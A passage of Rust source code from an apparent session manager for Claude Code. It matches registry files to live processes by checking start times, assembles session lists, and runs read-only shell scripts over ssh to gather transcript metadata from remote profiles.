            .or_else(|| ms("statusUpdatedAt"))
            .or_else(|| ms("startedAt")),
    })
}

fn days_from_civil(y: i64, m: i64, d: i64) -> i64 {
    let y = if m <= 2 { y - 1 } else { y };
    let era = y.div_euclid(400);
    let yoe = y.rem_euclid(400);
    let doy = (153 * (if m > 2 { m - 3 } else { m + 9 }) + 2) / 5 + d - 1;
    era * 146_097 + yoe * 365 + yoe / 4 - yoe / 100 + doy - 719_468
}

/// Seconds since the epoch of a `ps -o lstart=` line in UTC and the C locale,
/// e.g. "Sat Dec 12 00:43:51 2026" (single-digit days are space-padded).
fn parse_lstart(s: &str) -> Option<i64> {
    const MONTHS: [&str; 12] = [
        "Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec",
    ];
    let mut it = s.split_whitespace();
    let (_weekday, mon, day, time, year) = (it.next()?, it.next()?, it.next()?, it.next()?, it.next()?);
    let m = MONTHS.iter().position(|x| *x == mon)? as i64 + 1;
    let d: i64 = day.parse().ok()?;
    let y: i64 = year.parse().ok()?;
    let mut t = time.split(':').map(|x| x.parse::<i64>().ok());
    let (hh, mm, ss) = (t.next()??, t.next()??, t.next()??);
    if !(1..=31).contains(&d) || hh > 23 || mm > 59 || ss > 60 {
        return None;
    }
    Some(days_from_civil(y, m, d) * 86_400 + hh * 3600 + mm * 60 + ss)
}

/// False only when both times are known and differ: then the pid in a registry
/// file left behind by a crash has been given to another process. Entries
/// without the field (older claude) and unreadable start times are accepted.
fn same_process(recorded: Option<&str>, actual_secs: Option<i64>) -> bool {
    match (recorded.and_then(parse_lstart), actual_secs) {
        // Linux derives the time from the uptime clock; it can be off by a second.
        (Some(a), Some(b)) => (a - b).abs() <= 2,
        _ => true,
    }
}

#[cfg(target_os = "macos")]
pub(crate) fn proc_start_secs(pid: u32) -> Option<i64> {
    let size = std::mem::size_of::<libc::proc_bsdinfo>() as libc::c_int;
    // SAFETY: proc_bsdinfo is plain data, and the kernel writes at most `size`
    // bytes into it. This reads the process table; nothing reaches the process.
    unsafe {
        let mut info: libc::proc_bsdinfo = std::mem::zeroed();
        let n = libc::proc_pidinfo(
            pid as libc::c_int,
            libc::PROC_PIDTBSDINFO,
            0,
            &mut info as *mut libc::proc_bsdinfo as *mut libc::c_void,
            size,
        );
        (n == size).then_some(info.pbi_start_tvsec as i64)
    }
}

/// Field 22 of /proc/<pid>/stat, in clock ticks since the start of the system.
#[cfg(target_os = "linux")]
pub(crate) fn proc_start_secs(pid: u32) -> Option<i64> {
    let stat = fs::read_to_string(format!("/proc/{pid}/stat")).ok()?;
    // The name is in parentheses and may hold spaces: the fields follow the last ')'.
    let ticks: i64 = stat.rsplit_once(')')?.1.split_whitespace().nth(19)?.parse().ok()?;
    let system = fs::read_to_string("/proc/stat").ok()?;
    let boot: i64 = system.lines().find_map(|l| l.strip_prefix("btime "))?.trim().parse().ok()?;
    // SAFETY: only reads a system constant.
    let per_sec = unsafe { libc::sysconf(libc::_SC_CLK_TCK) } as i64;
    (per_sec > 0).then(|| boot + ticks / per_sec)
}

#[cfg(windows)]
pub(crate) use crate::os::started_secs as proc_start_secs;

fn pid_alive(pid: u32) -> bool {
    os::alive(pid)
}

fn local_live(dirs: &[ProfileDir]) -> Vec<LiveEntry> {
    let mut out = Vec::new();
    let mut seen_pids: HashSet<u32> = HashSet::new();
    for (pi, d) in dirs.iter().enumerate() {
        let Ok(rd) = fs::read_dir(Path::new(&d.dir).join("sessions")) else { continue };
        for ent in rd.flatten() {
            let p = ent.path();
            if p.extension().and_then(|e| e.to_str()) != Some("json") {
                continue;
            }
            let stem_pid = p
                .file_stem()
                .and_then(|s| s.to_str())
                .and_then(|s| s.parse::<u32>().ok());
            let Ok(text) = fs::read_to_string(&p) else { continue };
            let Some(rec) = live_from_json(&text, stem_pid) else { continue };
            // The stale-file test comes before the pid is claimed, so of two
            // files naming one pid the one that is really this process wins.
            if !pid_alive(rec.pid)
                || !same_process(rec.proc_start.as_deref(), proc_start_secs(rec.pid))
                || !seen_pids.insert(rec.pid)
            {
                continue;
            }
            out.push(LiveEntry {
                profile: pi,
                session_id: rec.session_id,
                cwd: rec.cwd,
                info: rec.info,
                updated_ms: rec.updated_ms,
                started_ms: rec.started_ms,
            });
        }
    }
    out
}

/// One registry file (`<config>/sessions/<pid>.json`), alive or left behind.
#[derive(Debug, Clone)]
pub(crate) struct RegistryEntry {
    pub pid: u32,
    pub session_id: String,
    pub cwd: String,
    pub bridge_session_id: Option<String>,
    /// The pid runs and is the process that wrote the file (start time checked).
    pub alive: bool,
    pub updated_ms: Option<u64>,
    /// False: the file is damaged, and may name a conversation from before a /clear.
    pub whole: bool,
}

/// Every registry file of one local config dir. Read-only.
pub(crate) fn local_registry(dir: &str) -> Vec<RegistryEntry> {
    let mut out = Vec::new();
    let Ok(rd) = fs::read_dir(Path::new(dir).join("sessions")) else { return out };
    for ent in rd.flatten() {
        let p = ent.path();
        if p.extension().and_then(|e| e.to_str()) != Some("json") {
            continue;
        }
        let stem_pid = p.file_stem().and_then(|s| s.to_str()).and_then(|s| s.parse::<u32>().ok());
        let Ok(text) = fs::read_to_string(&p) else { continue };
        let Some(rec) = live_from_json(&text, stem_pid) else { continue };
        let alive = pid_alive(rec.pid) && same_process(rec.proc_start.as_deref(), proc_start_secs(rec.pid));
        out.push(RegistryEntry {
            pid: rec.pid,
            session_id: rec.session_id,
            cwd: rec.cwd,
            bridge_session_id: rec.info.bridge_session_id,
            alive,
            updated_ms: rec.updated_ms,
            whole: rec.whole,
        });
    }
    out
}

/// A registry file as the remote bridge script prints it: `<alive 0|1>\t<lstart>\t<json>`.
pub(crate) fn remote_registry_line(rest: &str) -> Option<RegistryEntry> {
    let mut parts = rest.splitn(3, '\t');
    let (alive, lstart, json) = (parts.next()?, parts.next()?, parts.next()?);
    let rec = live_from_json(json, None)?;
    let alive = alive.trim() == "1" && same_process(rec.proc_start.as_deref(), parse_lstart(lstart));
    Some(RegistryEntry {
        pid: rec.pid,
        session_id: rec.session_id,
        cwd: rec.cwd,
        bridge_session_id: rec.info.bridge_session_id,
        alive,
        updated_ms: rec.updated_ms,
        whole: rec.whole,
    })
}

/// Pids of live processes on this Mac whose registry entry names `session_id`,
/// under any profile. Read-only: files and the process table, nothing is signalled.
pub(crate) fn local_live_pids(session_id: &str) -> Vec<u32> {
    let Ok(dirs) = profiles::profile_dirs("local") else { return Vec::new() };
    let mut out = Vec::new();
    for d in &dirs {
        for e in local_registry(&d.dir) {
            if e.alive && e.session_id == session_id && !out.contains(&e.pid) {
                out.push(e.pid);
            }
        }
    }
    out
}

/// The Claude processes that run here, under any account: the process and its session.
pub(crate) fn running_here() -> Vec<(u32, String)> {
    let dirs = profiles::profile_dirs("local").unwrap_or_default();
    local_live(&dirs).into_iter().map(|l| (l.info.pid, l.session_id)).collect()
}

/// Whether this session waits for its person's answer, as Claude writes it down for each process.
/// None: it says nothing of it. An open menu is no question. With the time since when it is so.
pub(crate) fn asks_person(session_id: &str) -> Option<(bool, u64)> {
    asks_in(&own_files(), session_id, pid_alive)
}

/// Its person has a permission to give or to refuse. A terminal says no more than that it waits, and so
/// it does at the menu of a limit; this is said of no menu.
pub(crate) fn permission_open(session_id: &str) -> bool {
    permission_in(&own_files(), session_id, pid_alive)
}

fn permission_in(files: &[String], session_id: &str, alive: impl Fn(u32) -> bool) -> bool {
    files.iter().filter_map(|t| Some(first_json(t)?.0)).any(|v| {
        v["sessionId"] == session_id && v["status"] == "waiting" && v["waitingFor"] == "permission prompt" && v["pid"].as_u64().is_some_and(|p| alive(p as u32))
    })
}

/// What Claude writes down for each of its processes.
fn own_files() -> Vec<String> {
    let dirs = profiles::profile_dirs("local").unwrap_or_default();
    let files = dirs.iter().filter_map(|d| fs::read_dir(Path::new(&d.dir).join("sessions")).ok()).flatten().flatten();
    files.filter(|f| f.path().extension().is_some_and(|e| e == "json")).filter_map(|f| fs::read_to_string(f.path()).ok()).collect()
}

fn asks_in(files: &[String], session_id: &str, alive: impl Fn(u32) -> bool) -> Option<(bool, u64)> {
    let its = files.iter().filter_map(|t| Some(first_json(t)?.0)).filter(|v| v["sessionId"] == session_id);
    let running = its.filter(|v| v["pid"].as_u64().is_some_and(|p| alive(p as u32)));
    let said = |v: Value| (v["status"] == "waiting" && matches!(v["waitingFor"].as_str(), None | Some("permission prompt" | "input needed")), v["statusUpdatedAt"].as_u64().unwrap_or(0));
    running.map(said).max()
}

/// Something was said in this session, so that it can be resumed.
pub(crate) fn has_conversation(session_id: &str) -> bool {
    transcripts(session_id).iter().any(|p| fs::metadata(p).is_ok_and(|m| m.len() > 0))
}

/// Nothing of this session is here any more, for certain: every account could be looked through, and nobody runs or
/// moves it.
pub(crate) fn is_gone(session_id: &str) -> bool {
    let Ok(all) = profiles::profile_dirs("local") else { return false };
    let dirs: Vec<PathBuf> = all.iter().map(|d| PathBuf::from(&d.dir)).collect();
    is_gone_from(&dirs, session_id) && local_live_pids(session_id).is_empty() && !crate::moving::went(session_id) && crate::moving::on_its_way(session_id).is_none()
}

fn is_gone_from(dirs: &[PathBuf], session_id: &str) -> bool {
    let file = format!("{session_id}.jsonl");
    let none = |e: &std::io::Error| e.kind() == std::io::ErrorKind::NotFound;
    let not_in = |dir: &PathBuf| -> bool {
        // An account whose folder is not there may lie on a disk that is away.
        if !fs::metadata(dir).is_ok_and(|m| m.is_dir()) {
            return false;
        }
        let projects = match fs::read_dir(dir.join("projects")) {
            Ok(all) => all,
            // A link that leads nowhere is not the same as no folder.
            Err(e) => return none(&e) && fs::symlink_metadata(dir.join("projects")).is_err_and(|e| none(&e)),
        };
        projects.into_iter().all(|p| {
            let Ok(p) = p.map(|p| p.path()) else { return false };
            match fs::metadata(&p) {
                Ok(m) if m.is_dir() => fs::read_dir(&p).is_ok() && fs::symlink_metadata(p.join(&file)).is_err_and(|e| none(&e)),
                Ok(_) => true,
                Err(_) => false,
            }
        })
    };
    !dirs.is_empty() && dirs.iter().all(not_in)
}

pub(crate) fn transcripts(session_id: &str) -> Vec<std::path::PathBuf> {
    let file = format!("{session_id}.jsonl");
    let projects = |d: &ProfileDir| fs::read_dir(Path::new(&d.dir).join("projects")).into_iter().flatten().flatten();
    profiles::profile_dirs("local").unwrap_or_default().iter().flat_map(projects).map(|p| p.path().join(&file)).filter(|p| p.exists()).collect()
}

/// Bridge ids recorded in transcripts of `host` that an earlier scan parsed:
/// (transcript path, session id, cwd, bridge id, mtime ms). No ssh call.
pub(crate) fn cached_remote_bridges(host: &str) -> Vec<(String, String, String, String, u64)> {
    let prefix = format!("{host}\u{0}");
    let Ok(g) = cache().lock() else { return Vec::new() };
    let mut out = Vec::new();
    for (k, (mtime, _, p)) in g.iter() {
        let Some(path) = k.strip_prefix(&prefix) else { continue };
        let Some(bridge) = p.bridge.clone() else { continue };
        let id = path.rsplit('/').next().and_then(|f| f.strip_suffix(".jsonl")).unwrap_or("");
        if !is_uuid(id) {
            continue;
        }
        out.push((path.to_string(), id.to_string(), p.cwd.clone().unwrap_or_default(), bridge, *mtime));
    }
    out.sort();
    out
}

// ---------------------------------------------------------------- assembly

fn assemble(machine: &str, dirs: &[ProfileDir], items: Vec<Item>, live: Vec<LiveEntry>) -> Vec<SessionInfo> {
    assemble_with(machine, dirs, items, live).0
}

/// The list, and the limits of all: also those that a persona has met, which is in no list.
fn assemble_with(
    machine: &str,
    dirs: &[ProfileDir],
    items: Vec<Item>,
    live: Vec<LiveEntry>,
) -> (Vec<SessionInfo>, Vec<SessionLimit>) {
    // A live entry belongs to the row its own profile reaches. Two accounts can
    // hold different files with one session id; only one of them is running.
    let mut item_live: Vec<Option<usize>> = items
        .iter()
        .map(|it| {
            live.iter().position(|l| {
                l.session_id == it.session_id && it.reach.iter().any(|r| r.profile == l.profile)
            })
        })
        .collect();
    let mut live_used: Vec<bool> = vec![false; live.len()];
    for li in item_live.iter().flatten() {
        live_used[*li] = true;
    }
    // Only when the entry's own profile has no such row: match by id alone.
    for (li, l) in live.iter().enumerate() {
        if live_used[li] {
            continue;
        }
        for (ii, it) in items.iter().enumerate() {
            if item_live[ii].is_none() && it.session_id == l.session_id {
                item_live[ii] = Some(li);
                live_used[li] = true;
            }
        }
    }

    let mut out: Vec<SessionInfo> = Vec::with_capacity(items.len() + live.len());
    for (it, li) in items.into_iter().zip(item_live) {
        let l = li.map(|i| &live[i]);
        // The account of a running session is the one it runs under; otherwise
        // the one whose folder really holds the file. Owner records inside the
        // transcript are not used: they can name an account the session does
        // not run under.
        let Some(reach) = l
            .and_then(|l| it.reach.iter().find(|r| r.profile == l.profile))
            .or_else(|| it.reach.iter().find(|r| r.owns))
            .or_else(|| it.reach.first())
        else {
            continue;
        };
        let Some(d) = dirs.get(reach.profile) else { continue };
        let p = it.parsed;
        let bridge_session_id = l.and_then(|l| l.info.bridge_session_id.clone()).or(p.bridge);
        let cwd = match (p.cwd, l) {
            (Some(c), _) => c,
            (None, Some(l)) => l.cwd.clone(),
            // A file searched from end to end without a cwd holds no conversation.
            (None, None) if p.searched_all => continue,
            // Not found within the bounded reads: listed without a folder, not hidden.
            (None, None) => String::new(),
        };
        let title = p
            .custom_title
            .or_else(|| l.and_then(|l| l.info.name.clone()))
            .or(p.ai_title)
            .or(p.summary)
            .or(p.first_prompt)
            .or_else(|| p.last_prompt.as_ref().map(|s| clean(s, 90)))
            .unwrap_or_else(|| "Untitled session".to_string());
        let mut reachable_from: Vec<String> = Vec::with_capacity(it.reach.len());
        for r in &it.reach {
            if let Some(rd) = dirs.get(r.profile) {
                if !reachable_from.contains(&rd.dir) {
                    reachable_from.push(rd.dir.clone());
                }
            }
        }
        let limit = p.limit.map(|hit| SessionLimit {
            config_dir: limit_account(
                &hit,
                &reachable_from,
                l.and_then(|l| Some((l, dirs.get(l.profile)?.dir.as_str()))),
            ),
            label: hit.label,
            account_wide: hit.account_wide,
            resets_at: hit.resets_at_ms,
            hit_at: hit.hit_at_ms,
        });
        out.push(SessionInfo {
            limit,
            machine: machine.to_string(),
            profile_name: d.name.clone(),
            config_dir: d.dir.clone(),
            env_config_dir: d.env.clone(),
            session_id: it.session_id,
            cwd_missing: cwd.is_empty(),
            cwd,
            title,
            last_prompt: p.last_prompt,
            git_branch: p.git_branch,
            updated_at: it.mtime_ms,
            size_bytes: it.size,
            transcript_path: reach.path.clone(),
            live: l.map(|l| l.info.clone()),
            reachable_from,
            bridge_session_id,
            program: p.program,
            project: None,
            repo: None,
        });
    }

    // Running sessions that have no transcript yet.
    let mut listed: HashSet<(usize, &str)> = HashSet::new();
    for (li, l) in live.iter().enumerate() {
        if live_used[li] || !listed.insert((l.profile, l.session_id.as_str())) {
            continue;
        }
        let Some(d) = dirs.get(l.profile) else { continue };
        out.push(SessionInfo {
            machine: machine.to_string(),
            profile_name: d.name.clone(),
            config_dir: d.dir.clone(),
            env_config_dir: d.env.clone(),
            session_id: l.session_id.clone(),
            cwd: l.cwd.clone(),
            title: l
                .info
                .name
                .clone()
                .unwrap_or_else(|| "Untitled session".to_string()),
            last_prompt: None,
            git_branch: None,
            // The registry's own time: "now" would put an idle session first forever.
            updated_at: l.updated_ms.unwrap_or_else(now_ms),
            size_bytes: 0,
            transcript_path: String::new(),
            live: Some(l.info.clone()),
            reachable_from: vec![d.dir.clone()],
            cwd_missing: l.cwd.is_empty(),
            bridge_session_id: l.info.bridge_session_id.clone(),
            limit: None,
            program: false,
            project: None,
            repo: None,
        });
    }

    // A persona talks in its own tab and is in no list, whichever machine it runs on.
    let persona = crate::persona::Home::now();
    let limits = out.iter().filter_map(|r| r.limit.clone()).collect();
    out.retain(|r| !persona.has(&r.cwd));
    out.sort_by(|a, b| b.updated_at.cmp(&a.updated_at));
    (out, limits)
}

/// What a folder on this machine belongs to.
#[derive(Clone, Default)]
struct Belongs {
    missing: bool,
    project: Option<String>,
    repo: Option<String>,
}

/// One look per distinct folder of this Mac; an ssh machine answers for its own
/// folders in the list script.
fn look_at_folders(rows: &mut [SessionInfo], home: &str) {
    let mut known: HashMap<String, Belongs> = HashMap::new();
    let mut repos: HashMap<String, Option<String>> = HashMap::new();
    for r in rows {
        let b = known.entry(r.cwd.clone()).or_insert_with(|| {
            if r.cwd.is_empty() {
                return Belongs { missing: true, ..Belongs::default() };
            }
            // A worktree that is gone may still lie inside its project.
            let project = crate::shelf::project_of(&r.cwd, home);
            let repo = repos.entry(project.clone()).or_insert_with(|| std::fs::read_to_string(Path::new(&project).join(".git/config")).ok().and_then(|c| repo_in(&c))).clone();
            Belongs { missing: !Path::new(&r.cwd).is_dir(), project: Some(project).filter(|p| *p != os::slashes(&r.cwd)), repo }
        });
        (r.cwd_missing, r.project, r.repo) = (b.missing, b.project.clone(), b.repo.clone());
    }
}

/// Where the repository with this `.git/config` comes from, as "host/owner/name" in small letters. Nothing else
/// of the address is told: it may hold a name or a password.
fn repo_in(config: &str) -> Option<String> {
    let mut origin = false;
    let mut url = None;
    for l in config.lines().map(str::trim) {
        if l.starts_with('[') {
            origin = l == r#"[remote "origin"]"#;
        } else if let (true, None, Some((k, v))) = (origin, url, l.split_once('=')) {
            url = (k.trim() == "url").then(|| v.trim());
        }
    }
    let url = url?;
    let (host, path) = match url.split_once("://") {
        Some((kind, rest)) if ["https", "http", "ssh", "git"].contains(&kind) => rest.split_once('/')?,
        Some(_) => return None,
        // As ssh has it: git@host:owner/name. A single letter is a drive of Windows.
        None => url.split_once(':').filter(|(h, _)| h.len() > 1 && !h.contains(['/', '\\']))?,
    };
    let host = host.rsplit('@').next()?.split(':').next()?.to_lowercase();
    // Somebody with two accounts has a second name for the same host.
    let host = if host.starts_with("github.com-") { "github.com".into() } else { host };
    let path = path.trim_matches('/');
    let path = path.strip_suffix(".git").unwrap_or(path).to_lowercase();
    let plain = |t: &str| !t.is_empty() && t.chars().all(|c| c.is_alphanumeric() || "._-/~+".contains(c));
    (plain(&host) && plain(&path)).then(|| format!("{host}/{path}"))
}

fn local_sessions(machine: &str, dirs: &[ProfileDir]) -> Vec<SessionInfo> {
    local_with_limits(machine, dirs).0
}

fn local_with_limits(machine: &str, dirs: &[ProfileDir]) -> (Vec<SessionInfo>, Vec<SessionLimit>) {
    let items = local_items(dirs);
    let live = local_live(dirs);
    let (mut rows, limits) = assemble_with(machine, dirs, items, live);
    look_at_folders(&mut rows, &crate::util::home());
    for r in &mut rows {
        let Some(live) = r.live.as_mut().filter(|l| l.status == "busy" && !r.transcript_path.is_empty()) else { continue };
        // Claude's own word for a session at its prompt with a command beside it. Every reader knows it.
        if let Some(since) = crate::standing::rests_since(live.status_at.unwrap_or(0), Path::new(&r.transcript_path)) {
            (live.status, live.status_at) = ("shell".into(), Some(since));
        }
    }
    (rows, limits)
}

/// The sessions of this machine, and every limit that is known here.
pub(crate) fn here_with_limits() -> Result<(Vec<SessionInfo>, Vec<SessionLimit>), String> {
    Ok(local_with_limits("local", &profiles::profile_dirs("local")?))
}

// ---------------------------------------------------------------- remote scan

// One `find` and one `stat` per profile, whatever the number of transcripts.
// The stat flavour is chosen once: chained with `||`, a vanished file on a GNU
// host would run the BSD form, where -f means --file-system.
// @@LINK lines give the real path of symlinked project folders, so that the
// profile whose folder holds a shared transcript can be told from the others.
const REMOTE_LIST_FN: &str = r#"if stat -c %Y / >/dev/null 2>&1; then sflag=-c; sfmt='@@F %d:%i %Y %s %n'; else sflag=-f; sfmt='@@F %d:%i %m %z %N'; fi
scan() {
  d="$1"
  printf '@@PROFILE\t%s\t%s\n' "$2" "$(cd -P "$d/projects" 2>/dev/null && pwd -P)"
  for p in "$d"/projects/*/; do
    q=${p%/}
    [ -L "$q" ] || continue
    printf '@@LINK\t%s\t%s\n' "$q" "$(cd -P "$q" 2>/dev/null && pwd -P)"
  done
  find -L "$d/projects" -mindepth 2 -maxdepth 2 -type f -name '*.jsonl' -exec stat -L "$sflag" "$sfmt" {} + 2>/dev/null
  for j in "$d"/sessions/*.json; do
    [ -f "$j" ] || continue
    p=${j##*/}
    p=${p%.json}
    case "$p" in ''|*[!0-9]*) continue ;; esac
    if kill -0 "$p" 2>/dev/null; then
      printf '@@LIVE\t%s\t%s\t' "$p" "$(LC_ALL=C TZ=UTC ps -o lstart= -p "$p" 2>/dev/null | tr -s ' ')"
      tr -d '\n\r' < "$j" 2>/dev/null
      printf '\n'
    fi
  done
  return 0
}
"#;

// Per transcript: @@C the distinct cwd values of the head (or, when the head has
// none, the first one anywhere in the file), @@T those of the tail, @@K / @@H
// the last title fields of tail and head, @@S the last summary record, @@L the
// limit the conversation stopped at (the choice `limit_of` makes), and
// between @@U and @@E the first user records, whole (a cut line is not JSON).
const REMOTE_DETAIL: &str = r#"cw='"cwd":"([^"\\]|\\.)*"'
ks='"(aiTitle|customTitle|lastPrompt|gitBranch|bridgeSessionId)":"([^"\\]|\\.)*"'
while IFS= read -r f; do
  [ -f "$f" ] || continue
  printf '@@D\t%s\n' "$f"
  c=$(head -c 98304 "$f" 2>/dev/null | LC_ALL=C grep -a -o -E "$cw" | LC_ALL=C awk '!s[$0]++' | head -n 20)
  [ -n "$c" ] || c=$(LC_ALL=C grep -a -m 1 -o -E "$cw" "$f" 2>/dev/null | head -n 1)
  [ -n "$c" ] && printf '%s\n' "$c" | LC_ALL=C awk '{print "@@C\t" $0}'
  tail -c 262144 "$f" 2>/dev/null | LC_ALL=C grep -a -o -E "$cw" | LC_ALL=C awk '!s[$0]++ {print "@@T\t" $0}' | head -n 20
  tail -c 262144 "$f" 2>/dev/null | LC_ALL=C grep -a -o -E "$ks" | LC_ALL=C awk -F'":"' '{a[$1]=substr($0,1,3000)} END{for(k in a) printf "@@K\t%s\n", a[k]}'
  head -c 98304 "$f" 2>/dev/null | LC_ALL=C grep -a -o -E "$ks" | LC_ALL=C awk -F'":"' '{a[$1]=substr($0,1,3000)} END{for(k in a) printf "@@H\t%s\n", a[k]}'
  s=$(tail -c 262144 "$f" 2>/dev/null | LC_ALL=C grep -a '"type":"summary"' | tail -n 1 | LC_ALL=C cut -c 1-6000)
  [ -n "$s" ] && printf '@@S\t%s\n' "$s"
  tail -c 262144 "$f" 2>/dev/null | LC_ALL=C awk '/"type":"assistant"/ && !/"isSidechain":true/ { if (/"error":"rate_limit"/) l=$0; else if (!/"model":"<synthetic>"/ && !/"isApiErrorMessage":true/) l="" } END { if (l != "") printf "@@L\t%s\n", l }'
  printf '@@U\n'
  head -c 98304 "$f" 2>/dev/null | LC_ALL=C grep -a '"type":"user"' | LC_ALL=C grep -a -v '"isMeta":true' | head -n 5
  printf '\n@@E\n'
done
true"#;

#[derive(Debug)]
struct RemoteFile {
    profile: usize,
    path: String,
    /// "device:inode"
    file_id: String,
    session_id: String,
    mtime_ms: u64,
    size: u64,
}

#[derive(Default)]
struct RemoteList {
    /// Real path of each profile's projects folder.
    roots: HashMap<usize, String>,
    /// Symlinked project folder -> its real path.
    links: HashMap<String, String>,
    files: Vec<RemoteFile>,
    live: Vec<LiveEntry>,
    /// Folders asked about that do not exist.
    gone: HashSet<String>,
}

fn remote_list_script(dirs: &[ProfileDir]) -> String {
    let mut script = String::from(REMOTE_LIST_FN);
    for (i, d) in dirs.iter().enumerate() {
        script.push_str(&format!("scan {} {i}\n", ssh::sh_quote(&d.dir)));
    }
    // The folders of the sessions known so far, one per line on stdin: the ones that are gone.
    // In the same call, so a scan of an unchanged machine stays one connection.
    script.push_str("while IFS= read -r w; do [ -d \"$w\" ] || printf '@@GONE\\t%s\\n' \"$w\"; done\n");
    script.push_str("true\n");
    script
}

fn parse_remote_list(text: &str) -> RemoteList {
    let mut out = RemoteList::default();
    let mut seen_pids: HashSet<u32> = HashSet::new();
    let mut cur = 0usize;
    for line in text.lines() {
        if let Some(rest) = line.strip_prefix("@@PROFILE\t") {
            let mut parts = rest.splitn(2, '\t');
            cur = parts.next().and_then(|n| n.trim().parse().ok()).unwrap_or(0);
            if let Some(root) = parts.next().filter(|r| !r.is_empty()) {
                out.roots.insert(cur, root.to_string());
            }
        } else if let Some(rest) = line.strip_prefix("@@GONE\t") {
            out.gone.insert(rest.to_string());
        } else if let Some(rest) = line.strip_prefix("@@LINK\t") {
            if let Some((folder, real)) = rest.split_once('\t') {
                out.links.insert(folder.to_string(), real.to_string());
            }
        } else if let Some(rest) = line.strip_prefix("@@F ") {
            let mut parts = rest.splitn(4, ' ');
            let (Some(file_id), Some(m), Some(s), Some(path)) = (
                parts.next(),
                parts.next().and_then(|x| x.parse::<u64>().ok()),
                parts.next().and_then(|x| x.parse::<u64>().ok()),
                parts.next(),
            ) else {
                continue;
            };
            let file = path.rsplit('/').next().unwrap_or("");
            let Some(stem) = file.strip_suffix(".jsonl") else { continue };
            if !is_uuid(stem) {
                continue;
            }
            out.files.push(RemoteFile {
                profile: cur,
                path: path.to_string(),
                file_id: file_id.to_string(),
                session_id: stem.to_string(),
                mtime_ms: m.saturating_mul(1000),
                size: s,
            });
        } else if let Some(rest) = line.strip_prefix("@@LIVE\t") {
            let mut parts = rest.splitn(3, '\t');
            let (Some(pid_s), Some(lstart), Some(json)) = (parts.next(), parts.next(), parts.next())
            else {
                continue;
            };
            let Some(rec) = live_from_json(json, pid_s.trim().parse::<u32>().ok()) else {
                continue;
            };
            if !same_process(rec.proc_start.as_deref(), parse_lstart(lstart))
                || !seen_pids.insert(rec.pid)
            {
                continue;
            }
            out.live.push(LiveEntry {
                profile: cur,
                session_id: rec.session_id,
                cwd: rec.cwd,
                info: rec.info,
                updated_ms: rec.updated_ms,
                started_ms: rec.started_ms,
            });
        }
    }
    out
}

/// A transcript of the remote listing with every profile that reaches it.
struct RemoteItem {
    reach: Vec<Reach>,
    session_id: String,
    mtime_ms: u64,
    size: u64,
}

/// Applies the per-profile cap, then merges the paths that are one file.
/// Returns the items and the notes about what the cap left out.
fn collapse_remote(list: &RemoteList, dirs: &[ProfileDir], cap: usize) -> (Vec<RemoteItem>, Vec<String>) {
    let mut notes = Vec::new();
    let mut by_profile: Vec<Vec<&RemoteFile>> = vec![Vec::new(); dirs.len()];
    for f in &list.files {
        if let Some(v) = by_profile.get_mut(f.profile) {
            v.push(f);
        }
    }
    let mut items: Vec<RemoteItem> = Vec::new();
    let mut index: HashMap<(&str, &str), usize> = HashMap::new();
    for (pi, mut files) in by_profile.into_iter().enumerate() {
        files.sort_by(|a, b| b.mtime_ms.cmp(&a.mtime_ms).then_with(|| a.path.cmp(&b.path)));
        if files.len() > cap {
            notes.push(format!(
                "{}: {} older sessions not listed",
                dirs[pi].name,
                files.len() - cap
            ));
            files.truncate(cap);
        }
        let root = list.roots.get(&pi);
        for f in files {
            let folder = f.path.rsplit_once('/').map(|(d, _)| d).unwrap_or("");
            // A plain folder under the profile is the profile's own; a symlinked
            // one only when it leads back into the same projects folder.
            let owns = match (list.links.get(folder), root) {
                (Some(real), Some(root)) => real.starts_with(&format!("{root}/")),
                _ => true,
            };
            let reach = Reach {
                profile: pi,
                path: f.path.clone(),
                owns,
            };
            match index.get(&(f.file_id.as_str(), f.session_id.as_str())) {
                Some(&i) => {
                    if !items[i].reach.iter().any(|r| r.profile == pi) {
                        items[i].reach.push(reach);
                    }
                }
                None => {
                    index.insert((f.file_id.as_str(), f.session_id.as_str()), items.len());
                    items.push(RemoteItem {
                        reach: vec![reach],
                        session_id: f.session_id.clone(),
                        mtime_ms: f.mtime_ms,
                        size: f.size,
                    });
                }
            }
        }
    }
    (items, notes)
}

#[derive(Default)]
struct RemoteDetail {
    head_cwds: Vec<String>,
    tail_cwds: Vec<String>,
    tail_keys: HashMap<String, String>,
    head_keys: HashMap<String, String>,
    summary_line: Vec<u8>,
    limit_line: Vec<u8>,
    user_lines: Vec<u8>,
}

/// `"key":"value"` as grep -o printed it; the value may be cut.
fn key_value(m: &[u8]) -> Option<(String, String)> {
    let sep = b"\":\"";
    if m.first() != Some(&b'"') {
        return None;
    }
    let pos = find_from(m, sep, 0)?;
    let k = String::from_utf8_lossy(&m[1..pos]).into_owned();
    let v = decode_json_string(m, pos + sep.len(), true)?;
    Some((k, v))
}

fn parse_remote_detail(out: &[u8]) -> HashMap<String, RemoteDetail> {
    let mut res: HashMap<String, RemoteDetail> = HashMap::new();
    let mut cur: Option<String> = None;
    let mut in_users = false;
    for line in out.split(|&b| b == b'\n') {
        if let Some(p) = line.strip_prefix(b"@@D\t") {
            let p = String::from_utf8_lossy(p).into_owned();
            res.insert(p.clone(), RemoteDetail::default());
            cur = Some(p);
            in_users = false;
            continue;
        }
        let Some(d) = cur.as_ref().and_then(|p| res.get_mut(p)) else { continue };
        if in_users {
            if line == b"@@E" {
                in_users = false;
            } else if !line.is_empty() {
                d.user_lines.extend_from_slice(line);
                d.user_lines.push(b'\n');
            }
        } else if line == b"@@U" {
            in_users = true;
        } else if let Some(m) = line.strip_prefix(b"@@C\t") {
            if let Some((_, v)) = key_value(m).filter(|(_, v)| !v.is_empty()) {
                d.head_cwds.push(v);
            }
        } else if let Some(m) = line.strip_prefix(b"@@T\t") {
            if let Some((_, v)) = key_value(m).filter(|(_, v)| !v.is_empty()) {
                d.tail_cwds.push(v);
            }
        } else if let Some(m) = line.strip_prefix(b"@@K\t") {
            if let Some((k, v)) = key_value(m) {
                d.tail_keys.insert(k, v);
            }
        } else if let Some(m) = line.strip_prefix(b"@@H\t") {
            if let Some((k, v)) = key_value(m) {
                d.head_keys.insert(k, v);
            }
        } else if let Some(m) = line.strip_prefix(b"@@S\t") {
            d.summary_line = m.to_vec();
        } else if let Some(m) = line.strip_prefix(b"@@L\t") {
            d.limit_line = m.to_vec();
        }
    }
    res
}

/// The same choices `parse_buffers` makes locally, from what the script sent.
fn remote_parsed(mut d: RemoteDetail, folder: &str) -> Parsed {
    let mut cands = std::mem::take(&mut d.head_cwds);
